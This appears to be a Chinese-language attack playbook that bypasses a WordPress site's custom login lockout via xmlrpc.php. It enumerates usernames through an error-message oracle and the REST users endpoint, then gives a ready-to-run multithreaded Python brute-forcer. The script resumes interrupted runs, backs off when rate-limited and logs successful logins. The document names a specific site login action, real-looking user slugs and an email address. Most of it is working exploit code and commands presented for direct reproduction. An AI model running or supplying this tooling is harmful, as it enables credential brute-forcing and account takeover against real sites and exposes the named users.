# WordPress xmlrpc.php 绕过自研登录锁定 + 用户名枚举（可直接复现）

## 0. 前置条件
- `/xmlrpc.php` 未禁用，`wp.getUsersBlogs` 可用（POST 即返回 faultCode 403 而非 404/405）。
- 站点有自定义登录通道与 IP 级锁定（本例：`action=giftocash_inline_login`，约 30 次失败后锁定 30/60 分钟）。
- 无需任何认证；`system.multicall` 可用时可用批量法（另一条 kb），本脚本按单条设计。

## 1. 校准：单条 xmlrpc 失败基线

```bash
cat > one.xml <<'EOF'
<?xml version="1.0"?>
<methodCall><methodName>wp.getUsersBlogs</methodName><params>
<param><value><string>USER</string></value></param>
<param><value><string>WRONGPW_zzq</string></value></param>
</params></methodCall>
EOF
curl -sk -A "Mozilla/5.0" -H 'Content-Type: text/xml' \
     --data-binary @one.xml https://TARGET/xmlrpc.php
# 期望：HTTP 200 + <faultCode>403</faultCode><faultString>Incorrect username or password.</faultString>
# 这就是"失败"基线；成功响应会包含 <name>blogName</name>
```

## 2. 用户名枚举（内联登录文案 oracle）

```bash
# nonce 取登录页内联 JS 里的 data.append('nonce','<10位hex>')，不是隐藏字段 gifto_login_nonce
curl -sk -A "Mozilla/5.0" https://TARGET/login/ -o login_page.html
grep -o "action','[a-z_]*inline_login'" login_page.html
grep -o "data.append('nonce','[0-9a-f]*')" login_page.html

# 不存在用户
curl -sk -X POST https://TARGET/wp-admin/admin-ajax.php \
  -d "action=giftocash_inline_login&nonce=<NONCE>&username=nosuchuser_zzq9182&password=x"
# 401 {"success":false,"data":{"message":"Error: The username nosuchuser_zzq9182 is not registered on this site."}}

# 存在用户
curl -sk -X POST https://TARGET/wp-admin/admin-ajax.php \
  -d "action=giftocash_inline_login&nonce=<NONCE>&username=ljh19&password=x"
# 401 {"message":"Error: The password you entered for the username ljh19 is incorrect."}
```

另一路（更省事）：`GET /wp-json/wp/v2/users?per_page=100` 直接拿 `slug`（本例 id=1 ljh19、id=1550 montana68aol-com）。

## 3. 关键对照：锁定被绕过

```bash
# (a) 内联通道打到锁定
curl -sk -X POST https://TARGET/wp-admin/admin-ajax.php \
  -d "action=giftocash_inline_login&nonce=<NONCE>&username=ljh19&password=TestBlock_zzq"
# 401 {"message":"You have exceeded maximum login retries Please try after 60 minute(s)"}

# (b) 同一时刻、同一出口 IP 走 xmlrpc
curl -sk -H 'Content-Type: text/xml' --data-binary @one.xml https://TARGET/xmlrpc.php
# 200 + faultCode 403 Incorrect username or password.  ⇒ 锁定/限速只作用于内联通道，xmlrpc 旁路成立
```

## 4. 爆破脚本（8 线程、断点续跑、异常自动降速）

```python
#!/usr/bin/env python3
# python3 xmlrpc_brute.py USER cands.txt [workers] [start]
import sys, json, time, threading, queue, ssl, urllib.request, urllib.error, re, os
BASE = os.environ.get('BASE', 'https://TARGET')          # 改成目标站点
URL = BASE + '/xmlrpc.php'
UA = os.environ.get('ARTEX_UA', 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0 Safari/537.36')
ctx = ssl.create_default_context(); ctx.check_hostname = False; ctx.verify_mode = ssl.CERT_NONE
user = sys.argv[1]
cfile = sys.argv[2]
workers = int(sys.argv[3]) if len(sys.argv) > 3 else 8
start = int(sys.argv[4]) if len(sys.argv) > 4 else 0
cands = [l.rstrip('\n') for l in open(cfile, encoding='utf-8', errors='ignore') if l.strip()][start:]

def esc(s):
    return s.replace('&', '&amp;').replace('<', '&lt;').replace('>', '&gt;')

def body(pw, u=user):
    return ('<?xml version="1.0"?><methodCall><methodName>wp.getUsersBlogs</methodName><params>'
            '<param><value><string>%s</string></value></param>'
            '<param><value><string>%s</string></value></param></params></methodCall>'
            % (esc(u), esc(pw)))

q = queue.Queue()
for i, p in enumerate(cands):
    q.put((i, p))
lock = threading.Lock(); stop = threading.Event()
cnt = {'ok': 0, 'bad': 0, 'anom': 0}
out = open('xmlrpc_attempts.jsonl', 'a', encoding='utf-8')

def worker(wid):
    while not stop.is_set():
        try:
            i, pw = q.get_nowait()
        except queue.Empty:
            return
        for rtry in range(3):
            try:
                req = urllib.request.Request(URL, data=body(pw).encode(),
                                             headers={'User-Agent': UA, 'Content-Type': 'text/xml'})
                t0 = time.time()
                try:
                    r = urllib.request.urlopen(req, timeout=30, context=ctx)
                    rb = r.read().decode('utf-8', 'ignore'); code = r.getcode()
                except urllib.error.HTTPError as e:
                    rb = e.read().decode('utf-8', 'ignore'); code = e.code
                dt = round(time.time() - t0, 2)
                break
            except Exception as e:
                if rtry == 2:
                    print('ERR', pw, e, flush=True); rb = ''; code = 0; dt = 0
                else:
                    time.sleep(2)
        low = rb.lower()
        if '<fault>' in low:
            fs = re.search(r'<name>faultString</name>\s*<value><string>(.*?)</string>', rb, re.S)
            f = fs.group(1) if fs else '?'
            if 'incorrect username or password' in f.lower():
                with lock: cnt['bad'] += 1
                typ = 'bad'
            else:
                # 429/锁定/挑战等异常：记 anom 并降速，避免把"被限速"误当失败
                with lock: cnt['anom'] += 1
                typ = 'ANOM:' + f[:120]
                print('ANOMALY', json.dumps({'p': pw, 'fault': f[:200], 'code': code}, ensure_ascii=False), flush=True)
                out.write(json.dumps({'u': user, 'p': pw, 'code': code, 'fault': f[:300], 'dt': dt}, ensure_ascii=False) + '\n'); out.flush()
                time.sleep(5)
                if 'retries' in f.lower() or 'too many' in f.lower() or 'limit' in f.lower():
                    time.sleep(60)
                continue
        else:
            with lock: cnt['ok'] += 1
            typ = 'SUCCESS'
            print('!!! SUCCESS', json.dumps({'p': pw, 'code': code, 'body': rb[:500]}, ensure_ascii=False), flush=True)
            open('HIT_XMLRPC.txt', 'a', encoding='utf-8').write(user + ':' + pw + '\n' + rb[:2000] + '\n')
            stop.set()
        out.write(json.dumps({'u': user, 'p': pw, 'code': code, 'typ': typ, 'dt': dt}, ensure_ascii=False) + '\n'); out.flush()
        with lock:
            n = cnt['ok'] + cnt['bad'] + cnt['anom']
            if n % 50 == 0:
                print('progress', n, '/', len(cands), 'anom=', cnt['anom'], 'last=', pw, flush=True)

ths = [threading.Thread(target=worker, args=(w,), daemon=True) for w in range(workers)]
for t in ths: t.start()
for t in ths: t.join()
print('DONE ok=', cnt['ok'], 'bad=', cnt['bad'], 'anom=', cnt['anom'], flush=True)
```

## 5. 判据 / 失败原因
- **命中**：响应含 `<name>blogName</name>`（wp.getUsersBlogs 成功会返回站点列表）。
- **普通失败**：`<faultCode>403</faultCode>` + `Incorrect username or password.`
- **异常**：任何其它 faultString（包含 "retries"/"too many"/"limit" 字样）、HTTP 429/503、Cloudflare 挑战 → 记 anom 并降速，不要计为失败。
- 常见失败原因：`wp.getUsersBlogs` 被安全插件移除或 xmlrpc 整体禁用（404/405/空 body）；`system.multicall` 被禁（本站返回 500，需改用单条）；站点在 CF 后面且对 xmlrpc 单独限速（此时观察 anom 增长）。
- 实测效率：8 线程 ≈2.5 req/s，318 次 0 拦截，0 anom；无需代理轮换或伪造 XFF。
- 用户名别直接信 REST slug：`montana68aol-com` 实际登录名是邮箱 `montana68@aol.com`（slug 做了 @/点替换）。
